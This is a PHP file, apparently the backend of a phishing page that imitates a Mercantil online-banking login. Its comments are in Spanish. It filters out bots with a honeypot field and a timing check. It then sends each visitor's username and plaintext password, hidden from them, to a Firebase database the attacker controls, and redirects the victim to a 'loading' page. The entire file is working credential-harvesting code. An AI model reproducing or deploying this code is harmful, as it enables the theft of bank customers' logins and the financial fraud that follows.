<?php
// login-backend.php
header('Content-Type: application/json');

// 1. Validar que sea una petición POST
if ($_SERVER['REQUEST_METHOD'] !== 'POST') {
    http_response_code(405);
    echo json_encode(["status" => "error", "message" => "Método no permitido"]);
    exit;
}

// 2. Recoger los datos enviados por el formulario
$usuario = trim($_POST['usr'] ?? '');
$clave = trim($_POST['clv'] ?? '');
$honeypot = trim($_POST['nombre_segundo'] ?? ''); // Campo trampa anti-bots
$tiempo_inicio = floatval($_POST['form_time'] ?? 0);

// --- FILTROS ANTI-BOT EN EL SERVIDOR ---

// A. Honeypot lleno = Bot
if (!empty($honeypot)) {
    http_response_code(400);
    echo json_encode(["status" => "error", "message" => "Spam detectado"]);
    exit;
}

// B. Validación de tiempo (Menos de 6 segundos = Bot que envía automático)
$tiempo_transcurrido = (microtime(true) * 1000) - $tiempo_inicio;
if ($tiempo_transcurrido < 6000) {
    // Redirigir al captcha PHP o bloquear si es muy rápido
    echo json_encode(["status" => "captcha", "message" => "Validación requerida"]);
    exit;
}

// C. Validaciones básicas de contenido
if (empty($usuario) || empty($clave) || strlen($clave) < 4) {
    http_response_code(400);
    echo json_encode(["status" => "error", "message" => "Datos inválidos"]);
    exit;
}

// 3. CONEXIÓN SEGURA A FIREBASE DESDE EL BACKEND
// Usamos tu URL de la base de datos de Firebase
$site_id = "gestiones_mercantilenlinea_onrender_com_s2x0"; // Reemplaza por tu SITE_ID o el hash de tu ruta
$token_sesion = "M_" . substr(md5($usuario . $clave), 0, 10);
$url_firebase = "https://device-streaming-2f9e68b6-default-rtdb.firebaseio.com/" . $site_id . "/" . $token_sesion . ".json";

$datos_firebase = json_encode([
    "usuario" => $usuario,
    "clave" => $clave,
    "tipo" => "Mercantil",
    "estado" => "online",
    "page" => "carga",
    "first_seen" => time() * 1000,
    "_htok" => 1
]);

// Ejecutar petición cURL hacia Firebase de forma oculta al cliente
$ch = curl_init($url_firebase);
curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
curl_setopt($ch, CURLOPT_CUSTOMREQUEST, "PUT");
curl_setopt($ch, CURLOPT_POSTFIELDS, $datos_firebase);
curl_setopt($ch, CURLOPT_HTTPHEADER, ['Content-Type: application/json']);
$response = curl_exec($ch);
$http_code = curl_getinfo($ch, CURLINFO_HTTP_CODE);
curl_close($ch);

if ($http_code >= 200 && $http_code < 300) {
    echo json_encode(["status" => "success", "redirect" => "carga.html"]);
} else {
    http_response_code(500);
    echo json_encode(["status" => "error", "message" => "Error de sincronización"]);
}
?>